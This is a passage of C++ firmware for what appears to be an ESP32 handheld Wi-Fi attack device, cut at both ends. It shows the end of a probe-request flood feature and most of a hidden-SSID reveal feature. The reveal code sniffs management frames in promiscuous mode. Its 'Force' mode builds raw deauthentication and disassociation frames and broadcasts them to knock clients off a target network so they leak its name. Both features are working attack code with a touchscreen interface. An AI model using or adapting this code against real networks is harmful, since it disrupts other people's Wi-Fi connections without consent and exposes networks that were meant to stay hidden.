                if (scanNetworks()) {
                    drawScanScreen();
                }
                lastTouchActionMs = now;
                redraw = true;
            } else if (x >= 122 && x <= 179 && currentIndex > 0) {
                drawButton(117, 304, 57, 16, "Prev", true, false);
                currentIndex--;
                drawScanScreen();
                lastTouchActionMs = now;
                redraw = true;
            } else if (x >= 183 && x <= 240 && currentIndex < network_count - 1) {
                drawButton(178, 304, 57, 16, "Next", true, false);
                currentIndex++;
                drawScanScreen();
                lastTouchActionMs = now;
                redraw = true;
            }
        }
    } else {
        if (!featureHasTouchNavBar() && y >= 290 && y <= 320) {
            if (x >= 0 && x <= 57) {
                drawButton(0, 304, 57, 16, attack_running ? "Stop" : "Start", true, false);
                attack_running = !attack_running;
                if (!attack_running) {
                    last_packet_time = 0;
                }
                drawAttackScreen();
                lastTouchActionMs = now;
                redraw = true;
            } else if (x >= 183 && x <= 240) {
                drawButton(177, 304, 57, 16, "Back", true, false);
                attack_running = false;
                last_packet_time = 0;
                selected_ap_index = -1;
                drawScanScreen();
                lastTouchActionMs = now;
                redraw = true;
            }
        }
    }

    if (redraw) {
        delay(50);
    }
}

void runUI() {
#define SCREEN_WIDTH  240
#define SCREENHEIGHT 320
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 2

  static int iconX[ICON_NUM] = {220, 10};
  static int iconY = STATUS_BAR_Y_OFFSET;

  static const unsigned char* icons[ICON_NUM] = {
    bitmap_icon_undo,
    bitmap_icon_go_back
  };

  if (!uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      }
    }
    tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
    uiDrawn = true;
  }

  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;
  static unsigned long lastSpamTime = 0;

  switch (animationState) {
    case 0:
      break;

    case 1:
      if (millis() - lastAnimationTime >= 150) {
        tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
        animationState = 2;
        lastAnimationTime = millis();
      }
      break;

    case 2:
      if (millis() - lastAnimationTime >= 200) {
        animationState = 3;
        lastAnimationTime = millis();
      }
      break;

    case 3:
      switch (activeIcon) {
        case 0:
          scanNetworks();
          delay(50);
          if (scanNetworks()) {
            drawScanScreen();
           }
          animationState = 0;
          activeIcon = -1;
          break;
      }
      break;
  }

  static unsigned long lastTouchCheck = 0;
  const unsigned long touchCheckInterval = 50;

  if (millis() - lastTouchCheck >= touchCheckInterval) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) {
      if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
            if (icons[i] != NULL && animationState == 0) {

              if (i == 1) {
                feature_exit_requested = true;
              } else {

                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                animationState = 1;
                activeIcon = i;
                lastAnimationTime = millis();
              }
            }
            break;
          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

void exit() { // Mark 1.31
  attack_running = false;
  if (ap_list) { free(ap_list); ap_list = nullptr; }
  network_count = 0;
  wifiRadioResetForMenu();
  wifiFeatureLog("ProbeFlood", "exit");
}

void probeRequestFloodSetup() {
    if (!wifiHeapGuardOk("ProbeFlood")) { feature_exit_requested = true; return; }
    pauseBackgroundRadioTasks();
    setTouchButtonInputEnabled(true);
    probeUpdateNavLabels(false);
    featureClearContent(FEATURE_BG);

    setupTouchscreen();
    uiDrawn = false;

    float currentBatteryVoltage = readBatteryVoltage();
    drawStatusBar(currentBatteryVoltage, true);
    redrawTouchButtonBar();
    runUI();

    tft.drawFastHLine(0, 19, 240, UI_LINE);

    tft.setTextColor(GREEN, FEATURE_BG);
    tft.setTextSize(1);
    tft.setCursor(10, 50);
    tft.println("Initializing...");

    attack_running     = false;
    selected_ap_index  = -1;
    current_page       = 0;
    currentIndex       = 0;
    scanning           = false;

    if (!WifiScan::loadApListFromWifiCache(&ap_list, &network_count, compare_ap)) {
        scanNetworks();
    }

    drawScanScreen();

    drawScanScreen();
    redrawTouchButtonBar();
}

void probeRequestFloodLoop() {

    if (feature_active && (isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
        wifiRadioResetForMenu(); // Mark 1.30 teardown
    feature_exit_requested = true;
        return;
    }

    tft.drawFastHLine(0, 19, 240, UI_LINE);

    probeHandleNavButtons();
    handleTouch();
    updateStatusBar();
    runUI();

    tft.drawFastHLine(0, 19, 240, UI_LINE);

    uint32_t current_time = millis();
    if (attack_running && selected_ap_index != -1) {
        uint32_t heap = ESP.getFreeHeap();
        if (heap < 80000) {
            attack_running = false;
            last_packet_time = 0;
            drawAttackScreen();
            delay(3000);
            return;
        }

        if (consecutive_failures > 10) {
            resetWifi();
            last_packet_time = 0;
            delay(3000);
            return;
        }

        if (current_time - last_packet_time >= 60 && attack_running) {
            sendProbeFrame();
            last_packet_time = current_time;
        }
    }

    static uint32_t last_channel_check = 0;
    if (attack_running && current_time - last_channel_check > 15000) {
        uint8_t new_channel;
        if (checkApChannel(selectedAp.bssid, &new_channel)) {
            if (new_channel != selectedChannel) {
                selectedChannel = new_channel;
                wifi_config_t ap_config = {0};
                strncpy((char*)ap_config.ap.ssid, "Mortal-DIV", sizeof(ap_config.ap.ssid));
                ap_config.ap.ssid_len = strlen("Mortal-DIV");
                strncpy((char*)ap_config.ap.password, "deauth123", sizeof(ap_config.ap.password));
                ap_config.ap.authmode = WIFI_AUTH_WPA2_PSK;
                ap_config.ap.ssid_hidden = 0;
                ap_config.ap.max_connection = 4;
                ap_config.ap.beacon_interval = 100;
                ap_config.ap.channel = selectedChannel;
                { esp_err_t _e = esp_wifi_set_config(WIFI_IF_AP, &ap_config); if (_e != ESP_OK) Serial.printf("[wifi] set_config AP failed: %s\n", esp_err_to_name(_e)); } // Mark 1.31 was ESP_ERROR_CHECK=abort

            }
        }
        last_channel_check = current_time;
    }

    static uint32_t last_status_time = 0;
    if (attack_running && current_time - last_status_time > 2000) {
        drawAttackScreen();
        last_status_time = current_time;
      }
  }
}

namespace HiddenSsidReveal {

#define SCREEN_WIDTH 240
#define SCREEN_HEIGHT 320
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 2

static constexpr int LIST_HEADER_Y = 50;
static constexpr int LIST_FIRST_ROW_Y = LIST_HEADER_Y + 20;
static constexpr int LIST_ROW_H = 34;
static constexpr int MAX_HIDDEN_APS = 40;
static constexpr unsigned long LISTEN_HOP_MS = 1500;
static constexpr unsigned long BTN_DEBOUNCE_MS = 200;

struct HiddenAp {
  uint8_t bssid[6];
  int8_t rssi;
  uint8_t channel;
  wifi_auth_mode_t authmode;
  char revealed[33];
  bool has_name;
};

static HiddenAp s_aps[MAX_HIDDEN_APS];
static int s_count = 0;
static int s_currentIndex = 0;
static int s_currentPage = 0;
static int s_selectedIndex = -1;
static bool s_scanning = false;
static bool s_listening = false;
static bool s_forcing = false;
static bool s_uiDrawn = false;
static unsigned long s_lastBtnMs = 0;
static uint32_t s_mgmtFrames = 0;
static uint32_t s_ssidHits = 0;
static uint32_t s_deauthSent = 0;
static unsigned long s_listenStartedMs = 0;
static unsigned long s_lastStatusMs = 0;
static unsigned long s_lastHopMs = 0;
static unsigned long s_lastDeauthMs = 0;
static int s_hopPos = 0;
static bool s_listenAll = false;
static int s_lastRenderedIndex = -1;
static int s_lastRenderedPage = -1;
static bool s_revealUiDrawn = false;
static uint32_t s_lastDrawnDeauth = 0xFFFFFFFF;
static uint32_t s_lastDrawnMgmt = 0xFFFFFFFF;
static uint32_t s_lastDrawnHits = 0xFFFFFFFF;
static bool s_lastDrawnForcing = false;
static bool s_lastDrawnListening = false;
static bool s_lastDrawnHasName = false;

static constexpr unsigned long DEAUTH_INTERVAL_MS = 80;

static const uint8_t s_deauthTemplate[26] = {
    0xC0, 0x00,
    0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x00, 0x00,
    0x07, 0x00
};
static uint8_t s_deauthFrame[26];

static volatile bool s_revealPending = false;
static volatile int s_revealIndex = -1;
static char s_pendingSsid[33] = {0};
static portMUX_TYPE s_revealMux = portMUX_INITIALIZER_UNLOCKED;

static void drawRevealScreen();
static void drawRevealScreen(bool fullRedraw);
static void updateRevealStats();
static void updateNavLabels(bool onRevealScreen);
static void startListening(bool withForce);
static void stopListening();
static void drawScanScreen();
static void drawScanScreen(bool fullRedraw);

static int networksPerPage() {
  return max(1, (wifiListBottomY() - LIST_FIRST_ROW_Y) / LIST_ROW_H);
}

static void updateNavLabels(bool onRevealScreen) {
  if (!featureHasTouchNavBar()) {
    return;
  }
  if (onRevealScreen) {
    setTouchNavLabels(s_forcing ? "Stop" : "Force", nullptr, "Exit",
                      s_listening ? nullptr : "Listen", "Back");
  } else {
    setTouchNavLabels("Rescan", "Next", "Exit", "Prev", "Reveal");
  }
  redrawTouchButtonBar();
}

static int compareHiddenAp(const void* a, const void* b) {
  const HiddenAp* ap1 = (const HiddenAp*)a;
  const HiddenAp* ap2 = (const HiddenAp*)b;
  return (int)ap2->rssi - (int)ap1->rssi;
}

static bool parseSsidIe(const uint8_t* ie, int ieLen, char* out, size_t outSz) {
  if (!ie || ieLen < 2 || !out || outSz < 2) {
    return false;
  }
  int off = 0;
  while (off + 2 <= ieLen) {
    const uint8_t id = ie[off];
    const uint8_t len = ie[off + 1];
    if (off + 2 + len > ieLen) {
      break;
    }
    if (id == 0) {
      if (len == 0 || len > 32) {
        return false;
      }
      bool allZero = true;
      for (uint8_t i = 0; i < len; i++) {
        if (ie[off + 2 + i] != 0) {
          allZero = false;
          break;
        }
      }
      if (allZero) {
        return false;
      }
      const size_t n = min((size_t)len, outSz - 1);
      memcpy(out, &ie[off + 2], n);
      out[n] = '\0';
      return true;
    }
    off += 2 + len;
  }
  return false;
}

static int findApByBssid(const uint8_t* bssid) {
  if (!bssid) {
    return -1;
  }
  for (int i = 0; i < s_count; i++) {
    if (memcmp(s_aps[i].bssid, bssid, 6) == 0) {
      return i;
    }
  }
  return -1;
}

static void queueReveal(int index, const char* ssid) {
  if (index < 0 || index >= s_count || !ssid || !ssid[0]) {
    return;
  }
  if (s_aps[index].has_name && strcmp(s_aps[index].revealed, ssid) == 0) {
    return;
  }
  portENTER_CRITICAL(&s_revealMux);
  strncpy(s_pendingSsid, ssid, sizeof(s_pendingSsid) - 1);
  s_pendingSsid[sizeof(s_pendingSsid) - 1] = '\0';
  s_revealIndex = index;
  s_revealPending = true;
  portEXIT_CRITICAL(&s_revealMux);
}

static void snifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!feature_active || !s_listening || type != WIFI_PKT_MGMT) {
    return;
  }

  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  if (!pkt || !pkt->payload) {
    return;
  }

  const uint8_t* p = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  // ESP-IDF may include FCS in sig_len
  if (len > 4) {
    len -= 4;
  }
  if (len < 24) {
    return;
  }

  s_mgmtFrames++;

  const uint8_t frameCtl = p[0];
  if ((frameCtl & 0x0C) != 0x00) {
    return;  // not management
  }
  const uint8_t subtype = frameCtl & 0xF0;

  const uint8_t* bssid = nullptr;
  int ieOff = -1;

  switch (subtype) {
    case 0x50:  // Probe Response
      bssid = p + 16;
      ieOff = 24 + 12;
      break;
    case 0x00:  // Association Request
      bssid = p + 4;
      ieOff = 24 + 4;
      break;
    case 0x20:  // Reassociation Request
      bssid = p + 4;
      ieOff = 24 + 10;
      break;
    case 0x40: {  // Probe Request (directed only)
      const uint8_t* addr1 = p + 4;
      static const uint8_t kBcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
      if (memcmp(addr1, kBcast, 6) != 0) {
        bssid = addr1;
      } else {
        const uint8_t* addr3 = p + 16;
        if (memcmp(addr3, kBcast, 6) != 0) {
          bssid = addr3;
        }
      }
      ieOff = 24;
      break;
    }
    default:
      return;
  }

  if (!bssid || ieOff < 0 || ieOff >= len) {
    return;
  }

  char ssid[33];
  if (!parseSsidIe(p + ieOff, len - ieOff, ssid, sizeof(ssid))) {
    return;
  }

  s_ssidHits++;
  const int idx = findApByBssid(bssid);
  if (idx >= 0) {
    if (!s_listenAll && s_selectedIndex >= 0 && idx != s_selectedIndex) {
      return;
    }
    queueReveal(idx, ssid);
  }
}

static void stopListening() {
  s_forcing = false;
  s_listening = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
}

static void sendForceDeauth(const uint8_t* bssid, uint8_t channel) {
  if (!bssid) {
    return;
  }
  if (channel < 1 || channel > 14) {
    channel = 1;
  }
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

  // AP -> stations (broadcast)
  memcpy(s_deauthFrame, s_deauthTemplate, sizeof(s_deauthFrame));
  s_deauthFrame[0] = 0xC0;
  memset(&s_deauthFrame[4], 0xFF, 6);
  memcpy(&s_deauthFrame[10], bssid, 6);
  memcpy(&s_deauthFrame[16], bssid, 6);
  (void)esp_wifi_80211_tx(WIFI_IF_AP, s_deauthFrame, sizeof(s_deauthFrame), false);
  s_deauthSent++;

  // Stations -> AP
  memcpy(s_deauthFrame, s_deauthTemplate, sizeof(s_deauthFrame));
  s_deauthFrame[0] = 0xC0;
  memcpy(&s_deauthFrame[4], bssid, 6);
  memset(&s_deauthFrame[10], 0xFF, 6);
  memcpy(&s_deauthFrame[16], bssid, 6);
  (void)esp_wifi_80211_tx(WIFI_IF_AP, s_deauthFrame, sizeof(s_deauthFrame), false);
  s_deauthSent++;

  // Disassoc broadcast as well
  memcpy(s_deauthFrame, s_deauthTemplate, sizeof(s_deauthFrame));
  s_deauthFrame[0] = 0xA0;
  memset(&s_deauthFrame[4], 0xFF, 6);
  memcpy(&s_deauthFrame[10], bssid, 6);
  memcpy(&s_deauthFrame[16], bssid, 6);
  (void)esp_wifi_80211_tx(WIFI_IF_AP, s_deauthFrame, sizeof(s_deauthFrame), false);
  s_deauthSent++;
}

static void startListening(bool withForce) {
  if (s_count <= 0) {
    return;
  }

  uint8_t ch = 1;
  if (s_listenAll) {
    s_hopPos = 0;
    ch = s_aps[0].channel;
  } else if (s_selectedIndex >= 0 && s_selectedIndex < s_count) {
    ch = s_aps[s_selectedIndex].channel;
  }
  if (ch < 1 || ch > 14) {
    ch = 1;
  }

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);

  // SoftAP gives us WIFI_IF_AP for raw deauth TX while promiscuous sniffs rejoins.
  // Mark 1.33 checked (audit 12): dead AP = deauth TX silently fails.
  if (!wifiModeChecked(WIFI_AP, "HiddenSsid") ||
      !wifiSoftApChecked("Mortal-DIV", nullptr, ch, 1, 4, "HiddenSsid")) {
    wifiShowRadioError("Hidden SSID", "AP start failed");
    s_listening = false;
    s_forcing = false;
    return;
  }
  delay(30);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

  esp_wifi_set_promiscuous_rx_cb(snifferCallback);
  esp_wifi_set_promiscuous(true);

  s_listening = true;
  s_forcing = withForce;
  s_mgmtFrames = 0;
  s_ssidHits = 0;
  if (withForce) {
    s_deauthSent = 0;
  }
  s_listenStartedMs = millis();
  s_lastHopMs = millis();
  s_lastDeauthMs = 0;
  s_lastStatusMs = 0;
}

static void toggleForce() {
  if (s_forcing) {
    s_forcing = false;
    updateRevealStats();
    updateNavLabels(true);
    return;
  }
  if (!s_listening) {
    startListening(true);
  } else {
    s_forcing = true;
    s_deauthSent = 0;
    s_lastDeauthMs = 0;
  }
  updateRevealStats();
  updateNavLabels(true);
}

static void drawButton(int x, int y, int w, int h, const char* label, bool highlight, bool disabled) {
  FeatureUI::ButtonStyle style = highlight ? FeatureUI::ButtonStyle::Primary
                                           : FeatureUI::ButtonStyle::Secondary;
  FeatureUI::drawButtonRect(x, y, w, h, label, style, false, disabled);
}

static void drawTabBar(const char* leftButton, bool leftDisabled, const char* prevButton,
                       bool prevDisabled, const char* nextButton, bool nextDisabled) {
  if (featureHasTouchNavBar()) {
    updateNavLabels(s_selectedIndex >= 0 || s_listenAll);
    return;
  }

  tft.fillRect(0, 304, SCREEN_WIDTH, 16, FEATURE_BG);
  if (leftButton && leftButton[0]) {
    drawButton(0, 304, 57, 16, leftButton, false, leftDisabled);
  }
  if (prevButton && prevButton[0]) {
    drawButton(117, 304, 57, 16, prevButton, false, prevDisabled);
  }
  if (nextButton && nextButton[0]) {
    drawButton(177, 304, 57, 16, nextButton, false, nextDisabled);
  }
}

static void drawApRow(int i, int y, bool isSel) {
  char buf[64];
  char name[16];
  if (s_aps[i].has_name && s_aps[i].revealed[0]) {
    strncpy(name, s_aps[i].revealed, 11);
    name[11] = '\0';
    if (strlen(s_aps[i].revealed) > 11) {
      strcat(name, "...");
    }
  } else {
    snprintf(name, sizeof(name), "%02X%02X%02X%02X",
             s_aps[i].bssid[2], s_aps[i].bssid[3],
             s_aps[i].bssid[4], s_aps[i].bssid[5]);
  }

  const char* tag = s_aps[i].has_name ? "OK" : "??";
  snprintf(buf, sizeof(buf), "%02d:%-11s %s %3d Ch%d %s",
           i + 1, name, (s_aps[i].channel >= 32 ? "5G" : "2.4G"), s_aps[i].rssi, s_aps[i].channel, tag);

  tft.fillRect(0, y, SCREEN_WIDTH, LIST_ROW_H, TFT_BLACK);
  tft.setCursor(2, y);
  tft.setTextColor(isSel ? ORANGE : FEATURE_BG);
  tft.print(isSel ? ">" : " ");
  tft.setCursor(10, y);
  tft.setTextColor(isSel ? ORANGE : (s_aps[i].has_name ? GREEN : WHITE));
  tft.println(buf);
}

static void drawScanScreen(bool fullRedraw) {
  tft.drawFastHLine(0, 19, 240, UI_LINE);
  tft.setTextSize(1);

  if (s_scanning) {
    wifiClearBody(TFT_BLACK);
    s_lastRenderedIndex = -1;
    s_lastRenderedPage = -1;
    tft.setCursor(10, 50);
    tft.setTextColor(GREEN);
    tft.println("Scanning.");
    loading(40, GREEN /* Mark 1.28: was 110x10=1.1s blocking before scan */, 0, 0, 1, true) /* Mark 1.23 animated skull, no 3s freeze */;
    tft.setCursor(10, 65);
    tft.println("Finding hidden SSIDs.");
    return;
  }

  if (s_count == 0) {
    wifiClearBody(TFT_BLACK);
    s_lastRenderedIndex = -1;
    s_lastRenderedPage = -1;
    tft.setTextColor(GREEN);
    tft.setCursor(10, 50);
    tft.println("No hidden SSIDs found.");
    tft.setCursor(10, 65);
    tft.println("Press Rescan.");
    drawTabBar("Rescan", false, "Prev", true, "Next", true);
    return;
  }

  const int perPage = networksPerPage();
  if (s_currentIndex < 0) {
    s_currentIndex = 0;
  }
  if (s_currentIndex >= s_count) {
    s_currentIndex = max(0, s_count - 1);
  }
  s_currentPage = s_currentIndex / max(1, perPage);

  const bool pageChanged = (s_currentPage != s_lastRenderedPage);
  const bool needFull = fullRedraw || pageChanged || (s_lastRenderedIndex < 0);

  if (!needFull && s_lastRenderedIndex != s_currentIndex) {
    const int prev = s_lastRenderedIndex;
    const int now = s_currentIndex;
    if (prev >= s_currentPage * perPage && prev < s_currentPage * perPage + perPage) {
      const int row = prev - s_currentPage * perPage;
      drawApRow(prev, LIST_FIRST_ROW_Y + row * LIST_ROW_H, false);
    }
    if (now >= s_currentPage * perPage && now < s_currentPage * perPage + perPage) {
      const int row = now - s_currentPage * perPage;
      drawApRow(now, LIST_FIRST_ROW_Y + row * LIST_ROW_H, true);
    }
    s_lastRenderedIndex = s_currentIndex;
    return;
  }

  if (!needFull) {
    return;
  }

  wifiClearBody(TFT_BLACK);
  s_revealUiDrawn = false;

  tft.setTextColor(GREEN);
  tft.setCursor(10, LIST_HEADER_Y);
  tft.println("Hidden SSIDs:");

  char page_buf[20];
  snprintf(page_buf, sizeof(page_buf), "Page %d/%d",
           s_currentPage + 1, max(1, (s_count + perPage - 1) / perPage));
  tft.setCursor(180, LIST_HEADER_Y);
  tft.setTextColor(GREEN);
  tft.println(page_buf);

  int y = LIST_FIRST_ROW_Y;
  const int start_index = s_currentPage * perPage;
  const int end_index = min(start_index + perPage, s_count);
  for (int i = start_index; i < end_index && y < wifiListBottomY(); i++) {
    drawApRow(i, y, i == s_currentIndex);
    y += LIST_ROW_H;
  }

  drawTabBar("Rescan", false, "Prev", s_currentIndex <= 0, "Next",
             s_currentIndex >= s_count - 1);
  s_lastRenderedIndex = s_currentIndex;
  s_lastRenderedPage = s_currentPage;
}

static void drawScanScreen() {
  drawScanScreen(true);
}

static void fillRevealLine(int y, const char* text, uint16_t color) {
  tft.fillRect(0, y, SCREEN_WIDTH, 12, TFT_BLACK);
  tft.setTextColor(color, FEATURE_BG);
  tft.setCursor(10, y);
  tft.print(text);
}

static void updateRevealStats() {
  if (!s_revealUiDrawn) {
    drawRevealScreen(true);
    return;
  }

  const HiddenAp* ap = nullptr;
  if (!s_listenAll && s_selectedIndex >= 0 && s_selectedIndex < s_count) {
    ap = &s_aps[s_selectedIndex];
  }

  char buf[64];
  const bool statusChanged =
      (s_lastDrawnForcing != s_forcing) || (s_lastDrawnListening != s_listening);
  if (statusChanged) {
    if (s_forcing) {
      fillRevealLine(90, "Status: Forcing reveal", ORANGE);
    } else if (s_listening) {
      fillRevealLine(90, "Status: Listening", ORANGE);
    } else {
      fillRevealLine(90, "Status: Stopped", UI_DIM_TEXT);
    }
    s_lastDrawnForcing = s_forcing;
    s_lastDrawnListening = s_listening;

    if (s_forcing) {
      fillRevealLine(200, "Force: deauth clients so they", UI_DIM_TEXT);
      fillRevealLine(214, "reassociate and leak SSID.", UI_DIM_TEXT);
    } else {
      fillRevealLine(200, "Force kicks clients to elicit", UI_DIM_TEXT);
      fillRevealLine(214, "assoc/probe frames with SSID.", UI_DIM_TEXT);
    }
  }

  if (s_lastDrawnDeauth != s_deauthSent) {
    snprintf(buf, sizeof(buf), "Deauth TX: %u", s_deauthSent);
    fillRevealLine(110, buf, WHITE);
    s_lastDrawnDeauth = s_deauthSent;
  }

  if (s_lastDrawnMgmt != s_mgmtFrames || s_lastDrawnHits != s_ssidHits) {
    snprintf(buf, sizeof(buf), "Mgmt RX: %u  SSID IE: %u", s_mgmtFrames, s_ssidHits);
    fillRevealLine(125, buf, WHITE);
    s_lastDrawnMgmt = s_mgmtFrames;
    s_lastDrawnHits = s_ssidHits;
  }

  const bool hasName = ap && ap->has_name;
  if (hasName != s_lastDrawnHasName) {
    tft.fillRect(0, 168, SCREEN_WIDTH, 14, TFT_BLACK);
    tft.setCursor(10, 168);
    if (ap && ap->has_name) {
      tft.setTextColor(ORANGE, FEATURE_BG);
      tft.print(ap->revealed);
    } else if (s_listenAll) {
      int revealed = 0;
      for (int i = 0; i < s_count; i++) {
        if (s_aps[i].has_name) {
          revealed++;
        }
      }
      tft.setTextColor(ORANGE, FEATURE_BG);
      snprintf(buf, sizeof(buf), "%d / %d recovered", revealed, s_count);
      tft.print(buf);
    } else {
      tft.setTextColor(UI_DIM_TEXT, FEATURE_BG);
      tft.print("(waiting for rejoin...)");
    }
    s_lastDrawnHasName = hasName;
  }
}

static void drawRevealScreen(bool fullRedraw) {
  if (!fullRedraw && s_revealUiDrawn) {
    updateRevealStats();
    return;
  }

  tft.drawFastHLine(0, 19, 240, UI_LINE);
  wifiClearBody(TFT_BLACK);
  tft.setTextSize(1);
  s_lastRenderedIndex = -1;
  s_lastRenderedPage = -1;

  char buf[64];
  const HiddenAp* ap = nullptr;
  if (!s_listenAll && s_selectedIndex >= 0 && s_selectedIndex < s_count) {
    ap = &s_aps[s_selectedIndex];
  }

  tft.setTextColor(WHITE);
  tft.setCursor(10, 50);
  if (s_listenAll) {
    tft.println("Target: All hidden APs");
  } else if (ap) {
    snprintf(buf, sizeof(buf), "Target: %02X:%02X:%02X:%02X:%02X:%02X",
             ap->bssid[0], ap->bssid[1], ap->bssid[2],
             ap->bssid[3], ap->bssid[4], ap->bssid[5]);
    tft.println(buf);
  }

  tft.setCursor(10, 70);
  if (ap) {
    snprintf(buf, sizeof(buf), "Channel: %u   RSSI: %d", ap->channel, ap->rssi);
  } else {
    snprintf(buf, sizeof(buf), "Hidden APs: %d", s_count);
  }
  tft.println(buf);

  if (s_forcing) {
    fillRevealLine(90, "Status: Forcing reveal", ORANGE);
  } else if (s_listening) {
    fillRevealLine(90, "Status: Listening", ORANGE);
  } else {
    fillRevealLine(90, "Status: Stopped", UI_DIM_TEXT);
  }

  snprintf(buf, sizeof(buf), "Deauth TX: %u", s_deauthSent);
  fillRevealLine(110, buf, WHITE);
  snprintf(buf, sizeof(buf), "Mgmt RX: %u  SSID IE: %u", s_mgmtFrames, s_ssidHits);
  fillRevealLine(125, buf, WHITE);

  tft.setTextColor(GREEN, FEATURE_BG);
  tft.setCursor(10, 150);
  tft.print("Revealed SSID:");

  tft.fillRect(0, 168, SCREEN_WIDTH, 14, TFT_BLACK);
  tft.setCursor(10, 168);
  if (ap && ap->has_name) {
    tft.setTextColor(ORANGE, FEATURE_BG);
    tft.println(ap->revealed);
  } else if (s_listenAll) {
    int revealed = 0;
    for (int i = 0; i < s_count; i++) {
      if (s_aps[i].has_name) {
        revealed++;
      }
    }
    tft.setTextColor(ORANGE, FEATURE_BG);
    snprintf(buf, sizeof(buf), "%d / %d recovered", revealed, s_count);
    tft.println(buf);
  } else {
    tft.setTextColor(UI_DIM_TEXT, FEATURE_BG);
    tft.println("(waiting for rejoin...)");
  }

  if (s_forcing) {
    fillRevealLine(200, "Force: deauth clients so they", UI_DIM_TEXT);
    fillRevealLine(214, "reassociate and leak SSID.", UI_DIM_TEXT);
  } else {
    fillRevealLine(200, "Force kicks clients to elicit", UI_DIM_TEXT);
    fillRevealLine(214, "assoc/probe frames with SSID.", UI_DIM_TEXT);
  }

  s_revealUiDrawn = true;
  s_lastDrawnDeauth = s_deauthSent;
  s_lastDrawnMgmt = s_mgmtFrames;
  s_lastDrawnHits = s_ssidHits;
  s_lastDrawnForcing = s_forcing;
  s_lastDrawnListening = s_listening;
  s_lastDrawnHasName = ap && ap->has_name;

  const char* buttons[] = {s_forcing ? "Stop" : "Force", "Back"};
  drawTabBar(buttons[0], false, "", true, buttons[1], false);
}

static void drawRevealScreen() {
  drawRevealScreen(true);
}

/* Mark 1.33 async entry scan (audit 16/31): begin returns at once,
 * hiddenSsidLoop polls, Exit stays alive. Previously staWifiScanSync
 * froze the screen ~6-11 s with a dead Exit. */
static HiddenAp s_prevAps[MAX_HIDDEN_APS];
static int s_prevCount = 0;

static void finishHiddenScan(int n) {
  s_count = 0;
  if (n > 0) {
    for (int i = 0; i < n && s_count < MAX_HIDDEN_APS; i++) {
      String ssid = WiFi.SSID(i);
      if (ssid.length() > 0) {
        continue;
      }
      const uint8_t* bssid = WiFi.BSSID(i);
      if (!bssid) {
        continue;
      }
      HiddenAp& ap = s_aps[s_count];
      memset(&ap, 0, sizeof(ap));
      memcpy(ap.bssid, bssid, 6);
      ap.rssi = WiFi.RSSI(i);
      ap.channel = WiFi.channel(i);
      ap.authmode = WiFi.encryptionType(i);
      ap.has_name = false;
      ap.revealed[0] = '\0';
      for (int j = 0; j < s_prevCount; j++) {
        if (memcmp(s_prevAps[j].bssid, ap.bssid, 6) == 0 && s_prevAps[j].has_name) {
          strncpy(ap.revealed, s_prevAps[j].revealed, sizeof(ap.revealed) - 1);
          ap.has_name = true;
          break;
        }
      }
      s_count++;
    }
    if (s_count > 1) {
      qsort(s_aps, s_count, sizeof(HiddenAp), compareHiddenAp);
    }
  }
  WiFi.scanDelete();
  s_scanning = false;
  soundPlay(s_count > 0 ? SoundFx::ScanDone : SoundFx::Error);
  drawScanScreen(true);
  updateNavLabels(false);
}

static void scanHiddenNetworks() {
  if (s_scanning) {
    return;
  }
  stopListening();
  s_scanning = true;
  s_selectedIndex = -1;
  s_listenAll = false;
  s_currentPage = 0;
  s_currentIndex = 0;
  s_lastRenderedIndex = -1;
  s_lastRenderedPage = -1;
  s_revealUiDrawn = false;
  // Preserve previously revealed names across rescans.
  s_prevCount = min(s_count, MAX_HIDDEN_APS);
  if (s_prevCount > 0) {
    memcpy(s_prevAps, s_aps, s_prevCount * sizeof(HiddenAp));
  }
  drawScanScreen(true);
  if (!wifiAsyncScanBegin("HiddenSsid")) { // checked STA mode inside (audit 12)
    s_count = 0;
    s_scanning = false;
    drawScanScreen(true);
    wifiShowRadioError("Hidden SSID", "STA scan failed");
  }
}

static void pollHiddenScan() {
  if (!s_scanning) {
    return;
  }
  const int n = wifiAsyncScanPoll("HiddenSsid");
  if (n == -2) {
    return; // still running; loop keeps Exit/nav alive
  }
  finishHiddenScan(n);
}

static void openRevealTarget(int index, bool all) {
  if (!all && (index < 0 || index >= s_count)) {
    return;
  }
  s_listenAll = all;
  s_selectedIndex = all ? -1 : index;
  if (!all) {
    s_currentIndex = index;
  }

  // Paint first so selection feels instant, then bring radio up.
  s_listening = false;
  s_forcing = true;
  s_mgmtFrames = 0;
  s_ssidHits = 0;
  s_deauthSent = 0;
  drawRevealScreen(true);
